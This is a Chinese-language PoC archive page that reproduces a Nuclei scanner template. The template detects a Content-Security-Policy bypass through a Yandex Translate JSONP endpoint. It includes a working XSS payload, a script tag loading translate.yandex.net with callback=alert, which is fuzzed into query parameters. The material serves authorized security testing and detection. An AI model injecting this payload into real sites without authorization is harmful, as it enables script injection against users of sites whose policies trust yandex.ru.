---
title: 'yandex-translate-csp-bypass: Content-Security-Policy Bypass - Yandex Translate'
cve: ''
severity: 中危
type: ''
vendor: ''
product: yandex-translate
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/yandex-translate-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/JaQcO3boocTq-r7O9Oq4EjkYf0H4U0Ui0LKdQRuQ6hQB5gd7Jh7cam5wwT95VGwFKGpBJEdBS73DAgawFPChOkBB_SU07e0-lqEBySZPxKIEKZCx7it-PXsA
references:
- https://s4e.io/tools/yandex-translate-content-security-policy-bypass-scanner
- https://chromium.googlesource.com/devtools/devtools-frontend/+/dee14d983039f08b350c4932efc983e89ceb7dbe/front_end/third_party/csp_evaluator/package/allowlist_bypasses/jsonp.ts
- https://blog.deteact.com/csp-bypass/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://csplite.com/csp/svc5/
- https://www.cobalt.io/blog/csp-and-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
---

# yandex-translate-csp-bypass: Content-Security-Policy Bypass - Yandex Translate

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JaQcO3boocTq-r7O9Oq4EjkYf0H4U0Ui0LKdQRuQ6hQB5gd7Jh7cam5wwT95VGwFKGpBJEdBS73DAgawFPChOkBB_SU07e0-lqEBySZPxKIEKZCx7it-PXsA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：yandex-translate
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: yandex-translate-csp-bypass

info:
  name: Content-Security-Policy Bypass - Yandex Translate
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,yandex-translate,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "yandex.ru"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: yandex_translate_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://translate.yandex.net/api/v1.5/tr.json/detect?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "yandex_translate_csp_xss == true"
# digest: 4a0a0047304502204131ed3c73853dd7cd27fd0898c3ed3e14fbf3d55f8270935541f39036ea53ca022100fa30451f88c1a58717e43cd487f23cc2dc9d4930c333768e365041aea5eae4fe:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yandex-translate-csp-bypass-content-security-policy-bypass-yandex-translate.yaml`](../../pocs/2025/2025_yandex-translate-csp-bypass-content-security-policy-bypass-yandex-translate.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/yandex-translate-csp-bypass.yaml
- https://s4e.io/tools/yandex-translate-content-security-policy-bypass-scanner
- https://chromium.googlesource.com/devtools/devtools-frontend/+/dee14d983039f08b350c4932efc983e89ceb7dbe/front_end/third_party/csp_evaluator/package/allowlist_bypasses/jsonp.ts
- https://blog.deteact.com/csp-bypass/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://csplite.com/csp/svc5/
- https://www.cobalt.io/blog/csp-and-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
